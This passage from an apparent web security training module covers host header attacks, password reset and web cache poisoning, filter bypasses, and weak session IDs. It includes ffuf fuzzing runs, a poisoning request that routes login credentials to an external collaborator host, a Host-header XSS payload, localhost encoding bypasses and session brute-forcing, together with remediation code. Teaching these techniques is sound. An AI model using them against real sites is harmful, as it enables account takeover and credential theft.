Furthermore, administrators should assess if caching is required. Web caches are essential in many circumstances; however, there may be others where they are unnecessary and only add deployment complexity. Another less drastic approach might be to limit caching to only static resources, such as stylesheets and scripts. This reduces the attack surface for web cache poisoning significantly. Though it can create new issues if an attacker can trick the web cache into caching a resource that is not actually static.


# Introduction to Host Header Attacks

---

## HTTP Host Header

The [Host header](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Host) is a mandatory header in HTTP/1.1 and specifies the host targeted by an HTTP request. This is particularly important in scenarios where a web server runs multiple web applications and needs to distinguish between them (`Virtual Hosts`). Depending on the value of the host header in a request, the web server responds with a different page. Virtual hosts are independent of DNS and allow multiple web applications to run on the same IP address and port (which is either port 80 or 443 by default for web applications). Since this is common practice, requests without a valid host header potentially lead to routing issues. 

Content Delivery Networks (CDNs) such as Akamai or Cloudflare also rely on the host header to determine which web application to serve. While CDNs typically host different web applications on separate machines, CDN traffic is, by its nature, routed over intermediary systems such as reverse proxies, web caches, and load balancers. These intermediary systems need to know where to forward the traffic, which they determine based on the request's host header.

To demonstrate this further, let's have a look at the following simple Apache configuration for a web server with two different virtual hosts:

```bash
<VirtualHost *:80>
    DocumentRoot "/var/www/testapp"
    ServerName testapp.htb
</VirtualHost>

<VirtualHost *:80>
    DocumentRoot "/var/www/anotherdomain"
    ServerName anotherdomain.org
</VirtualHost>
```

We can see that there are two entirely different web applications located on different paths on the local system. The difference lies in the `ServerName` directive, which instructs Apache to serve the corresponding web application based on the host header of the incoming request. For instance, we get routed to the first web application if the host header is `testapp.htb`:

![HTTP GET request to / on testapp.htb. Response is 200 OK with server details and content "Hello World!".](images/module-189-010.png)

However, we get served an entirely different response if the host header is `anotherdomain.org`:

![HTTP GET request to / on anotherdomain.org. Response is 200 OK with server details and content "This is an entirely different domain".](images/module-189-009.png)

For more details on vhosts and vhost brute forcing, check out the `Attacking Web Applications with Ffuf` module [here](https://academy.hackthebox.com/module/details/54).

---

## Host Header Vulnerabilities

Host header vulnerabilities result from the improper or unsafe handling of the host header by the web application. Vulnerable web applications trust the host header without proper validation or sanitization, which can lead to different vulnerabilities. For instance, since the host header is user-controllable, it should not be used for authentication checks. Improper handling of the host header can thus lead to authentication bypasses.

Web applications need to know the domain they are hosted on to generate absolute links, which are required in different situations, such as password reset links. If the domain is not stored in a configuration file and the web application uses the host header to generate absolute links without proper checks, it may be vulnerable to a vulnerability known as `password reset poisoning`.

In a real-world setting where a web application is hosted on the publicly accessible internet, host header vulnerabilities can be difficult to test for and detect, as it may be impossible to send requests with arbitrary host headers to the target. That is because of intermediate systems such as CDNs, which route the request based on the host header. Therefore, if the host header contains an invalid value, the intermediary system may not know where to route the traffic and may either drop the request or respond with an error. However, in these scenarios, host header attacks might still be exploitable when combined with other attack vectors, such as web cache poisoning.

---

## Override Headers

When discussing host header attacks, it is important to consider that there are other headers with a similar meaning to the host header that web servers may support and can thus be exploited for host header attacks. These headers are called `Override Headers` because they override the meaning of the original host header. Override headers include:

- X-Forwarded-Host
- X-HTTP-Host-Override
- Forwarded
- X-Host
- X-Forwarded-Server

Perhaps there are scenarios where validation is in place but only applied to the host header, not to override headers. If the web application supports override headers, this could lead to validation bypasses and enable host header attacks.


# Authentication Bypass

Exploiting host header attacks is not trivial in most cases. For some host header attacks, we need to understand how the web application works, how it uses the host header, and which values we need to inject to bypass checks.

In our first host header attack example, we will examine a simple vulnerable web application that performs an authentication check based on the host header.

---

## Identification & Exploitation

When accessing the web application, we can see a simple website with an admin area:

![Simple Website page with navigation tabs for Home and Admin Area. Contains a Lorem Ipsum text section and a news update: "We have added an admin area!".](images/module-189-013.png)

However, when we attempt to access the admin area at `/admin.php`, we notice that we are unauthorized to do so:

![Simple Website page with navigation tabs for Home and Admin Area. Admin Area section displays "Unauthorized! The admin area can only be accessed locally!" News update: "We have added an admin area!".](images/module-189-012.png)

The web application displays an error that states `The admin area can only be accessed locally!`. That warning is phrased in a way that suggests the admin area can only be accessed from the internal network of the web application. How does the web application check whether a request comes from an internal network or an external source?

The most apparent option would be to check the IP address of the request. This can be done in PHP using the `$_SERVER['REMOTE_ADDR']` variable. However, checking the source IP address may cause issues if the site is behind a reverse proxy. Another way would be to check the host header, which leaves the web application vulnerable to host header attacks.

When we set the host header to `localhost`, indicating that the website was accessed locally, we can bypass the authentication check and access the admin area:

![HTTP GET request to /admin.php on localhost. Response includes HTML with "Admin Area" and "Welcome Admin!" message.](images/module-189-011.png)

## Fuzzing

If the web application accepts only specific IP addresses of an internal network, manual testing is impossible due to the large number of private IP addresses. However, we can fuzz the host header to check if we can bypass the authentication check. For instance, if we want to create a wordlist of the `192.168.0.0-192.168.255.255` private IP address range, we could use a bash script similar to the following:

```bash
for a in {0..255}; do
    for b in {0..255}; do
        echo "192.168.$a.$b"
    done
done > ips.txt
```

We can then use a fuzzer like [ffuf](https://github.com/ffuf/ffuf) to fuzz the host header for IP addresses that bypass the host header check:

```shell
ffuf -u http://IP:PORT/admin.php -w ips.txt -H 'Host: FUZZ' -fs 752

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v1.4.1-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://IP:PORT/admin.php
 :: Wordlist         : FUZZ: ips.txt
 :: Header           : Host: FUZZ
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405,500
 :: Filter           : Response size: 752
________________________________________________

192.168.178.28          [Status: 200, Size: 747, Words: 49, Lines: 36, Duration: 0ms]
192.168.178.32          [Status: 200, Size: 747, Words: 49, Lines: 36, Duration: 0ms]
192.168.178.156         [Status: 200, Size: 747, Words: 49, Lines: 36, Duration: 0ms]
```

For more information on fuzzing with ffuf, have a look at the [Attacking Web Applications with Ffuf](https://academy.hackthebox.com/module/details/54) module.


# Password Reset Poisoning

The first step of exploiting host header attacks is to determine if and how a web application uses the host header. To do that, we can manipulate the host header in a request and check for changes in the response. Do changes in the host header influence the response? If yes, how? Is there a way to exploit these changes by manipulating the host header in a certain way? If a web application uses absolute links anywhere, it should be tested for host header vulnerabilities.

Password reset poisoning is a reasonably common vulnerability resulting from the improper use of the host header to construct password reset links.

---

## Identification

After starting the exercise below, we see a simple web application that presents a login screen. After logging in with the provided credentials, the page displays some basic user information:

![Web page showing status "logged in" with email htb-stdnt@httpattacks.htb. Description: "This is the user for HackTheBox Academy students." Navigation includes Home, About, Contact, and Log out.](images/module-189-019.png)

There does not seem to be anything interesting here, so let's move on. When investigating the network traffic, we can see that the web application uses absolute links to load stylesheets and script files. We can test for a potential host header injection by sending a request with a manipulated host header and checking whether the web application uses this manipulated host header to construct absolute links:

![HTTP GET request to /login.php on evil.htb. Response includes HTML with links to stylesheets: bootstrap.min.css and signin.css.](images/module-189-016.png)

In the above screenshot, we can see that a manipulated host header with the value `evil.htb` results in the website reflecting the value in the URLs for the stylesheets. That is because the web application uses the host header to determine the domain for absolute links. This, by itself, is not an exploitable vulnerability, however. In this lab, we cannot send special characters in the host header to escalate this to an XSS because the web server rejects requests with such invalid host headers. Besides, without an additional vulnerability such as web cache poisoning, we cannot force a victim's browser to send a request with a manipulated host header. Therefore, a reflected XSS attack via the host header by itself is not exploitable. 

Let's investigate the password reset functionality. When we reset our password, we get the following message:

![Email input form with "Submit" button. Message displayed: "Success! Details have been sent via email."](images/module-189-018.png)

So the web application most likely sends a password reset link via email. In this lab, we do not have access to an email account; however, a quick look behind the scenes reveals that the web application does indeed send an email looking like this:

![Email with subject "Password Reset" to htb-stdnt@httpattacks.htb. Contains a link to reset password: 127.0.0.1:8000/pw_reset.php?token=....](images/module-189-015.png)

We successfully identified that the web application uses the host header to construct absolute links. Additionally, we know that the application sends password reset links with a password reset token via email. How could we exploit this?

---

## Exploitation

To successfully exploit password reset poisoning, we need to send a password reset request with the victim's email address and a manipulated host header that points to a domain under our control. The web application uses the manipulated host header to construct the password reset link such that the link points to our domain. When the victim now clicks the password reset link, we will be able to see the request on our domain. Most importantly, the request contains the victim's password reset token in the URL. This allows us to steal the reset token, reset the victim's password, and then take over their account.

Let's execute a password reset poisoning attack against the admin user with the email address `admin@httpattacks.htb` on our vulnerable web application. To exfiltrate the data, we can use a tool like Burp Collaborator, which is only available in the `Burp Professional` license, or the free tool [Interactsh](https://github.com/projectdiscovery/interactsh). In particular, we can use the browser version which is available here: [https://app.interactsh.com/](https://app.interactsh.com/). After a couple of seconds, we obtain a domain name that we can then use in the host header in the password reset request for the admin user:

![HTTP POST request to /reset.php on cfatjbh2vtc0000rfn0gg8ipj8ryyyybb.oast.fun. Includes username admin@httpattacks.htb. Response is 200 OK with server details and cache control headers.](images/module-189-014.png)

The web application sends a password reset link to the admin user using an absolute link that it constructed from the manipulated host header we provided. When the admin user clicks the link, we can see the request on the Interactsh website:

![HTTP GET request to /pw_reset.php with token on cezg3yf2vtc00000dhy0g8xab9cyyyyyb.oast.fun. Connection set to close, content type is application/x-www-form-urlencoded](images/module-189-017.png)

We can now use the admin user's password reset token to reset the password and log in with the admin account.

Password reset poisoning is a vulnerability that requires user interaction, as the victim needs to click the poisoned link to enable the attacker to steal the password reset token. Most web applications use HTML to format emails and, in particular, links. HTML code may obfuscate the link's target URL, so that victims might not notice the poisoned domain name until after they have already clicked the link. However, at that point, it is too late as the attacker has already obtained the password reset token.

---

## Solving the lab

Due to technical limitations, the lab does not have access to the public internet. Thus, we cannot use [https://app.interactsh.com/](https://app.interactsh.com/) to exfiltrate data, as it cannot be accessed from the lab instance. Instead, the lab contains a custom implementation on the virtual host `interactsh.local`. All requests to `interactsh.local` are logged, just like [https://app.interactsh.com/](https://app.interactsh.com/) logs all requests to the generated subdomain. To retrieve the logged requests, we have to access the URL `/log` on the virtual host `interactsh.local`.


# Web Cache Poisoning

Host header attacks are frequently combined with web cache poisoning vulnerabilities in real-world attack vectors. If the web application uses an unkeyed header to construct absolute links, the web cache can potentially be poisoned. However, the host header is often part of the cache key, making web cache poisoning unlikely to be exploitable unless the web server accepts override headers. When the web application supports override headers to construct links, and these headers are unkeyed, web cache poisoning becomes potentially exploitable.

---

## Identification

After starting the web application in the exercise below, we see a login view. Since we do not have credentials, there is not much we can do at this point. So let's investigate the web application for keyed parameters. We can apply the same logic from the previous sections to determine that both the path and the host header are keyed. There are no GET parameters to test.

Additionally, we can see that the web application uses the host header to construct the absolute URL of a JavaScript import and the action of the login form:

![HTTP GET request to /login.php on testhost.htb. Response includes HTML form with action to http://testhost.htb/login.php, method "post", and heading "Please sign in".](images/module-189-021.png)

Since the host header is keyed, it alone is not sufficient to poison the cache for other users. However, if we try to inject override headers, the web application prefers the override header `X-Forwarded-Host` over the host header. Applying the same testing logic, we can deduce that the X-Forwarded-Host header is unkeyed, making the web application vulnerable to web cache poisoning. Keep in mind that we need to use a fresh value for the host header to act as a cache buster:

![HTTP GET request to /login.php on freshvalue.htb with X-Forwarded-Host: evil.htb. Response includes HTML form with action to http://evil.htb/login.php, method "post", and heading "Please sign in".](images/module-189-020.png)

---

## Exploitation

We could exploit this in two different ways:

- Since the web application uses our malicious input for a JavaScript import, we could point it to a server under our control, host a script file, and execute an XSS attack against all users who get served the poisoned cache
- Since the web application also uses our malicious input for the action of the login form, we could point it to a server under our control and wait for a user to log in. This would send the login credentials to our server

We will implement the second approach. To do that, let's use `interact.sh` again: [https://app.interactsh.com/](https://app.interactsh.com/). Copy the domain generated by interact.sh to the X-Forwarded-Host header. Now we just need to know the host header that other users are using for the application. In a real-world setting, this value would be obvious as we already know the target's URL, for instance, `www.hackthebox.com`. In our case, let's assume the domain is `admin.hostheaders.htb`. So the full request to poison the cache looks like this:

```http
GET /login.php HTTP/1.1
Host: admin.hostheaders.htb
X-Forwarded-Host: cf187gp2vtc0000b03cgg8owd3ayyyyyb.oast.fun


```

We should send the request twice and ensure that the second request is a cache hit. Now we just have to wait for another user to log in. After some time, we should see a request on `interact.sh` containing the administrator's credentials:

![HTTP POST request to /login.php on cf187gp2vtc00000b3ceg8owd3ayyyyyb.oast.fun. Includes headers for accept, encoding, and user-agent. Contains username admin and a password.](images/module-189-022.png)


# Bypassing Flawed Validation

If a web application uses the host header for any purpose, it is not uncommon for the application to implement certain checks to attempt to catch requests with manipulated host headers. In this section, we will examine a flawed validation function that leaves the web application vulnerable to host header attacks.

---

## Identification

Let's assume our target web application resides at `bypassingchecks.htb`. When we visit the domain, we can see a simple web application that tells us that it implements host header validation:

![Simple Website page with navigation tabs for Home and Admin Area. Contains a Lorem Ipsum text section and a news update: "We have implemented host-header validation to protect us from hackers!".](images/module-189-025.png)

Looking at the network traffic in Burp, we can see that the application uses absolute URLs to load resources such as stylesheets and script files:

![HTTP GET request to / on bypassingchecks.htb. Response includes HTML with title "Welcome", a stylesheet link to style.css, and a script source main.js.](images/module-189-024.png)

However, when we attempt to send a request with an arbitrary host header, the application responds with an error message, indicating that some sort of host header validation is implemented:

![HTTP GET request to / on evil.htb. Response is 200 OK with message "Host Header attack detected!".](images/module-189-023.png)

---

## Exploitation

To bypass the implemented filters, we need to consider how they might work and identify potential loopholes. We can deduce from the behavior that the web application probably implements a filter that checks the supplied host header against a pre-configured domain stored in a configuration file. Supplying an arbitrary domain in the host header will thus be caught by the filter. However, there may be other ways to bypass it.

For instance, since web applications may run on a non-default port during testing, the validation function that parses the host header might fail to include the port. We could try this by specifying an arbitrary port in the host header:

```http
GET / HTTP/1.1
Host: bypassingchecks.htb:1337

```

The web application does not respond with an error message but accepts the supplied host header and constructs the absolute links with the incorrect port we provided. If we could combine this with a web cache poisoning attack, the result would be a defacement attack, where the target website is defaced by malicious input. If we display the response in the browser, we can see that the website now looks completely different. That is because the link to the stylesheet is broken and does not load the stylesheet properly. This also affects the script file loaded with an absolute link, thus also potentially breaking the functionality of the target site:

![Simple Website page with links to Home and Admin Area. Contains a Lorem Ipsum text section.](images/module-189-026.png)

However, a defacement attack does not allow us to target other users directly. Another common flaw in host header validation is that only the domain's suffix is checked, which allows subdomains to pass host header validation as well. However, if the filter does not correctly verify that the host header indeed contains a subdomain of the target domain, we may be able to supply a host header that contains the intended domain as a postfix. For instance, we can trick the filter by sending a request like this:

```http
GET / HTTP/1.1
Host: evilbypassingchecks.htb

```

We can register the domain `evilbypassingchecks.htb`, which is entirely independent of the domain `bypassingchecks.htb`, and then exploit the host header attack vectors discussed previously, such as web cache poisoning or password reset poisoning.

#### Bypassing Blacklists

While the above example implements a (flawed) whitelist approach, some applications also implement a less secure blacklist approach. Blacklist implementations are generally easier to bypass since they only block what the developers explicitly intended. Assume that a web application implements a blacklist filter for the host header that prevents access with a host header containing `localhost` or something equivalent. The most trivial blacklist may only contain `localhost` and `127.0.0.1`. However, there are many other values with the same meaning that an attacker could use to bypass this blacklist.

For instance, an attacker can supply the IP address in hexadecimal encoding: `0x7f000001`. We can verify that this is indeed equivalent to localhost by running the `ping` command:

```shell
ping 0x7f000001 -c 1

PING 0x7f000001 (127.0.0.1) 56(84) bytes of data.
64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.032 ms

--- 0x7f000001 ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 0.032/0.032/0.032/0.000 ms
```

We can see that `0x7f000001` gets resolved to localhost. The following is a list of additional options we could provide to bypass such a filter. We can again run a ping command with these values to confirm that they are equivalent to localhost:

- Decimal encoding: `2130706433`
- Hex encoding: `0x7f000001`
- Octal encoding: `0177.0000.0000.0001`
- Zero: `0`
- Short form: `127.1`
- IPv6: `::1`
- IPv4 address in IPv6 format: `[0:0:0:0:0:ffff:127.0.0.1]` or `[::ffff:127.0.0.1]`
- External domain that resolves to localhost: `localtest.me`


# Host Header Attacks Prevention

After discussing various methods for identifying and exploiting host header vulnerabilities, let's examine how we can protect ourselves against these attacks. Improper handling of the host header, combined with missing or flawed validation, is typically the source of host header attacks. In this section, we will examine samples of vulnerable code and configurations and discuss how to patch them. 

---

## Insecure Configurations

#### Blind Trust in the Host Header

The simplest and most obvious host header attacks arise from web applications that blindly trust the host header. This is quite rare in the real world, but it can happen if the developer is unaware that the user can manipulate the host header arbitrarily. Let's have a look at the following code snippet:

```php
$headers = getallheaders();
$host_header = $headers['Host'];

if (is_local_request($host_header)) {
    echo "Welcome Admin!";
} else {
    echo "Unauthorized! The admin area can only be accessed locally!";
    die();
}
```

If the function `is_local_request` only checks whether the host header is in a list of trusted values, this code is obviously vulnerable: an attacker can simply brute-force or deduce a trusted value and bypass authentication, as discussed a few sections ago. Generally, authentication checks should never rely on the host header. If the source of a request is needed, the remote IP address can be obtained by accessing `$_SERVER['REMOTE_ADDR']` in PHP. However, `an authentication process should generally rely on a secure authentication mechanism` such as password authentication with a secure password. Additionally, if a web application should be accessible only from a local network, external access must be restricted with firewall rules.

In particular, internal web applications should not be run on the same web server as external web applications and exposed publicly because this would allow access to internal web applications via virtual-host brute-forcing.

#### Improper Host Header Validation

Generally, a web application should avoid using the host header to alter the response content. In most cases, it is sufficient to store the web application's domain in a config file and use this value whenever an absolute URL needs to be constructed. The administrator should set this value during the initial setup of the web application. However, such a setting can still lead to vulnerabilities if the URL is checked improperly:

```php
function check_host($host_header) {
    return str_ends_with($host_header, get_config_value('domain'));
}

function create_reset_link($user, $host_header) {
	$token = generate_reset_token($user);

	if (check_host($host_header)) {
		return "http://" . $host_header . "/pw_reset.php?token=" . $token;
	}
	
	return "http://" . get_config_value('domain') . "/pw_reset.php?token=" . $token;
}
```

In the above code, the web application uses the host header to construct a password reset link. The header is checked against a domain name stored in the web application's configuration. However, this check is conducted improperly, which can lead to a potential password reset poisoning vulnerability. Since it is only checked if the host header ends with the stored domain, presumably to whitelist all subdomains of the configured domain as well, an attacker can bypass this check. He can do so by registering a domain with the configured domain as a postfix. For instance, if the web application stored the domain `vulndomain.htb`, an attacker can bypass the check by setting the host header to `evilvulndomain.htb` and conducting a password reset attack by registering this domain and stealing password reset tokens.

To fix this, web applications should rely entirely on the domain stored in the configuration:

```php
function create_reset_link($user, $host_header) {
	$token = generate_reset_token($user);	
	return "http://" . get_config_value('domain') . "/pw_reset.php?token=" . $token;
}
```

This way, an attacker cannot influence the domain using the host header. If the host header is required, it is essential to perform exact validation, rather than just prefix or postfix checks.

#### Further Remarks

To conclude this section, here are some general points to remember when web applications handle the host header.

Firstly, `relative URLs should be preferred` whenever possible since they are unaffected by the attacks discussed in the previous sections. However, sometimes we need to use absolute URLs. For instance, in password reset emails, absolute links are required. As previously discussed, the web application's domain should be configured by the administrator during initial setup and stored in a configuration file. This value can then be used to construct absolute URLs as needed.

Additionally, `the web server should be configured not to support any override headers`. This can make potential host header attack vectors harder to exploit or prevent them entirely.

Another important measure to prevent host header attacks is to patch issues related to the host header, even if they seem unexploitable. Consider the following simplified example:

```php
<?php
$headers = getallheaders();
$host_header = $headers['Host'];
?>

<script src="http://<?php echo $host_header ?>/test.js"></script>
```

The web application uses the host header to construct a link for a script file. There is an obvious reflected XSS here, with a request like the following:

```http
GET /index.php HTTP/1.1
Host: 127.0.0.1"></script><script>alert(1)</script><script src="

```

However, this reflected XSS vulnerability is unexploitable on its own since there is no easy way to force the victim's browser to inject the payload into the host header. Therefore, developers may ignore the issue and won't patch it. However, this vulnerability can quickly become exploitable in combination with web cache poisoning and potentially override headers. Therefore, it is important to patch issues like this, even if they appear unexploitable at first.

Lastly, host header attacks are not always exploitable, as intermediary systems may reject requests or route them differently if the host header is manipulated. However, `a web application should never rely on other systems' configuration to protect itself from vulnerabilities`. Therefore, host header vulnerabilities must be fixed, even if they seem unlikely to be exploited in a real-world deployment setting.


# Introduction to Session Puzzling

Sessions are essential in HTTP to provide context for actions taken by the user. As such, sessions are a common target of attackers, since stealing a user's active session allows them to effectively take over the victim's account. Therefore, vulnerabilities related to HTTP sessions often have a particularly high impact. In this module, we will discuss common vulnerabilities that arise from improper usage of session variables by a web application.

---

## HTTP is a stateless protocol

HTTP is a stateless protocol. In the [RFC7230](https://www.rfc-editor.org/rfc/rfc7230) for HTTP/1.1 it says: 

```txt
HTTP is defined as a stateless protocol, meaning that each request message can be understood in isolation
```

More specifically, this means that a request must not be viewed in the context of another request, but on its own. Requests are independent of each other. In a practical example, this means that in an online shop, a request to add an item to your cart and the subsequent request to process the payment are completely separate. So, how does the web application determine the total amount you need to pay for the items in your cart? Session variables, session tokens, and session cookies are used to provide the necessary context for performing related actions.

On the other hand, protocols such as TCP are `stateful` since they maintain a state. TCP includes a sequence number that ensures packets are received in the correct order. Therefore, two TCP packets cannot be viewed in isolation, but rather in the context of each other.

---

## Stateful & Stateless Session Tokens

Session tokens used in HTTP are generally either stateful or stateless. The difference lies in the amount of data stored on the web server. In stateful authentication, the server generates a random session token that identifies the client's session. The server then stores data linking the session token to the user in memory. For instance, a stateful session token in a cookie may look like this:

```http
Set-Cookie: PHPSESSID=hvplcmsh88ja77r3dutanmn68u;
```

The server needs to store which user in the database this specific session token is linked to, in order to identify the user when presented with the session token. We can access the content of the session variables in PHP on the web server in the `/var/lib/php/sessions/` directory:

```shell
ls -la /var/lib/php/sessions/

total 4
drwx-wx-wt 1 root     root     62 Jan 29 10:55 .
drwxr-xr-x 1 root     root     30 Jan 29 10:53 ..
-rw------- 1 www-data www-data 35 Jan 29 10:55 sess_hvplcmsh88ja77r3dutanmn68u
```

```shell
cat /var/lib/php/sessions/sess_hvplcmsh88ja77r3dutanmn68u

Username|s:8:"testuser";Active|b:1;
```

In the above example, the session variables of our session ID contain a `Username` string set to `testuser`, and a boolean `Active` that indicates whether we are authenticated.

On the other hand, stateless session tokens contain all the necessary information in the token itself. The token is protected using a cryptographic signature, ensuring that malicious actors cannot manipulate the data contained within the token to trick the web server. An example of stateless tokens are [JSON Web Tokens (JWTs)](https://www.rfc-editor.org/rfc/rfc7519). JWTs consist of three parts:

- General information about the JWT, including the signature algorithm
- The token body containing all information relating to the user's session
- The cryptographic signature protecting the token from manipulation

A JWT in a cookie may look like this:

```http
Set-Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6Imh0Yi1zdGRudCIsImVtYWlsIjoiaHRiLXN0ZG50QGFjYWRlbXkuaHRiIiwidXNlcmlkIjo1fQ.SDV6L9UfR09hJ1C_hbRB1gWh-sjjqf_hYwOZG223Bkk
```

JWTs contain base64-encoded data. We can use a website like [jwt.io](https://jwt.io/) to inspect the session token. When doing so, we can see that the above token contains the following user data:

```json
{
  "sub": "1234567890",
  "name": "htb-stdnt",
  "email": "htb-stdnt@academy.htb",
  "userid": 5
}
```

The [Attacking Authentication Mechanisms](/module/details/170) module provides a more in-depth coverage of JWTs.

---

## Session Puzzling

[Session puzzling](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/06-Session_Management_Testing/08-Testing_for_Session_Puzzling) is a vulnerability that results from improper handling of session variables. The impact and severity depend heavily on the specific web application.

In PHP, stateful session tokens are used by default. After a session is created, the web server can store arbitrary data associated with the user's session in the `$_SESSION` array. Consider the following simplistic example:

```php
<?php
require_once ('db.php');
session_start();

// logout
if(isset($_POST['logout'])) {
	$_SESSION['user_id'] = 0;
	echo "Logged out";
	die();
}

// login
if(check_password($_POST['username'], $_POST['password'])) {
	$_SESSION['user_id'] = get_user_id($username);
    header("Location: profile.php");
    die();
} else {
	echo "Unauthorized";
}

?>
```

When we log in, the web server checks our username and password. If the login is successful, our user ID is stored in the session variables. We are then redirected to the post-login page. Accessing the post-login page directly without a prior login will likely not work, as the web server checks for a valid `user_id` in the session variables. Since we cannot manipulate session variables, we can access the post-login page only if we have previously logged in.

However, this code still contains an issue. When logging out, the session is not destroyed; instead, the `user_id` is set to zero. This can be a problem if zero is a valid user ID, for instance, for the admin user. In that case, an attacker could log into his own account, log out, and then access `/profile.php` to find that he is logged in as the admin user:

![Status page showing "logged in" with username "admin" and description "Secret Admin Information".](images/module-189-027.png)

This would be a simple session puzzling vulnerability due to an unsafe default value, as the default value for the `user_id` parameter is the user ID of the admin user.


# Weak Session IDs

Even if session variables are handled correctly, attackers might be able to steal other users' sessions if the session IDs themselves are not secure. Session IDs need to be sufficiently long and unguessable to be considered secure. Otherwise, an attacker might be able to obtain another user's session ID and hijack their account by brute-forcing or guessing it.

---

## Short Session IDs

If session IDs are not sufficiently long, an attacker can brute-force other users' active sessions and thus take over their accounts. A minimum length of `16 bytes` is stated by [OWASP](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html#session-id-length). This assumes that session IDs are unpredictable and random. Obviously, a session ID that is 16 bytes long is not secure if 12 of those bytes are fixed, since this would reduce the effective length down to 4 bytes, which is an insufficient length that can easily be brute-forced. Note that this is a measure of the underlying random value, not the string representation.

Let's examine a practical example of this. After starting the exercise, we can see a web application with a login view. When logging in, the response contains our session ID, which is only four characters long:

![HTTP POST request to /login.php on shortids.htb. Includes username htb-stdnt and password Academy_student!. Response is 302 Found, sets cookie sessionID=..., and redirects to profile.php.](images/module-189-028.png)

A length of four characters is not long enough to provide proper security. To demonstrate this, let's brute-force all possible session IDs to see if we can hijack another logged-in user's session. From the cookie, we can deduce that the session ID consists of lowercase letters and digits.

To create a wordlist, we can use `crunch`. We can install it using:

```shell
sudo apt install crunch
```

Afterward, we can create the wordlist we want using the following command:

```shell
crunch 4 4 "abcdefghijklmnopqrstuvwxyz1234567890" -o wordlist.txt
```

For more details on the syntax of crunch, check out the [Cracking Passwords with Hashcat](/module/details/20) module.

We can now use `ffuf` to fuzz all valid session IDs:

```shell
ffuf -u http://127.0.0.1/profile.php -b 'sessionID=FUZZ' -w wordlist.txt -fc 302 -t 10

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v1.4.1-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://127.0.0.1/profile.php
 :: Wordlist         : FUZZ: wordlist.txt
 :: Header           : Cookie: sessionID=FUZZ
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 10
 :: Matcher          : Response status: 200,204,301,302,307,401,403,405,500
 :: Filter           : Response status: 302
________________________________________________

a7sh                    [Status: 200, Size: 2262, Words: 497, Lines: 67, Duration: 6ms]
```

We found another valid session ID. After using it in Burp, we can see that we have successfully taken over the administrator's session:

![HTTP GET request to /profile.php on shortids.htb with cookie sessionID=a7sh. Response shows status "logged in" with username "admin".](images/module-189-032.png)

---

## Insufficient Randomness in Session IDs

In addition to being sufficiently long, session IDs need to be sufficiently random. If the randomness is insufficient or there are detectable patterns in the session IDs, an attacker may be able to brute-force other users' session IDs, as we did before. Randomness is generally measured using `entropy`. To be considered secure, session IDs should provide at least 64 bits of entropy according to [OWASP](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html#session-id-entropy). 

If we log in to the web application, we can see that the server sets a sufficiently long session ID that looks random:

![HTTP POST request to /login.php on lowentropy.htb. Includes username htb-stdnt and password Academy_student!. Response is 302 Found, sets cookie sessionID=..., and redirects to profile.php.](images/module-189-031.png)

To analyze the entropy of session IDs, we can use `Burp Sequencer`. To do so, we right-click the login request in Burp and click on `Send to Sequencer`. Afterward, switch to the Sequencer Tab. Make sure that Burp automatically detected the session cookie in the `Token Location Within Response` field and that the `Cookie` option is selected. We could also specify a custom location if we wanted to analyze the entropy of a different field in the response. Afterward, start the live capture.

Burp now sends many login requests to the web application and captures the session IDs for analysis. We should wait for Burp to collect at least 1000 session IDs to compute a meaningful result. Afterward, we can click on `Analyze` to view the results of the statistical analysis for all captured session IDs.

In this case, we can see that Burp estimates the entropy of the session IDs to be about 14 bits, which is significantly too low to be considered secure. In a real-world engagement, this would be a finding, as it allows an attacker to brute-force active user sessions.

![Burp Sequencer interface showing live capture paused. Summary indicates "extremely poor" randomness with effective entropy estimated at 14 bits. Requests: 1111, Errors: 0.](images/module-189-030.png)

Burp also displays a character position analysis. In this case, we can see that certain characters do not contribute to the overall entropy at all, meaning that these characters are fixed among all session IDs and not random:

![Graph showing usable bits of entropy for character positions. Each token converted to 14 bits, with adjustments for compression. Bars indicate bits contributed by each position.](images/module-189-029.png)


# Common Session Variables (Auth Bypass)

In our first instance of session puzzling, we will examine a basic scenario in which a session variable is reused in multiple places. Successfully identifying session puzzling vulnerabilities can be challenging. The process of identifying these types of vulnerabilities is similar to that for finding business logic vulnerabilities. We need to identify places where session variables are used and consider potential issues that could arise on the web server. Let's have a look at a basic example of common session variables that can lead to an authentication bypass.

---

## Identification

#### Overview of the Web Application

The exercise below is a simple web application that provides login functionality. After logging in with the provided credentials, the application displays basic user information:

![Status page showing "logged in" with username "htb-stdnt". Description: "This is the user for HackTheBox Academy students." Navigation includes Home, About, Contact, and Log out.](images/module-189-039.png)

When logging back out, we can see that the application also provides a `Forgot password` functionality. After providing our username, we have to answer a security question:

![Question prompt asking "What is 2+2?" with an answer input field and a "Submit" button.](images/module-189-038.png)

After answering the question correctly, we are allowed to set a new password for the account. Let's try to access another user's account by resetting their password. When trying to set the username `admin`, we can see the admin user's security question:

![Security question asking What is your first pet's name? with an answer input field and a Submit button.'](images/module-189-037.png)

Unfortunately, we do not know the answer to that question. So instead, let's analyze the network traffic to see if we can identify a session puzzling vulnerability.

#### Analyzing Session Variables

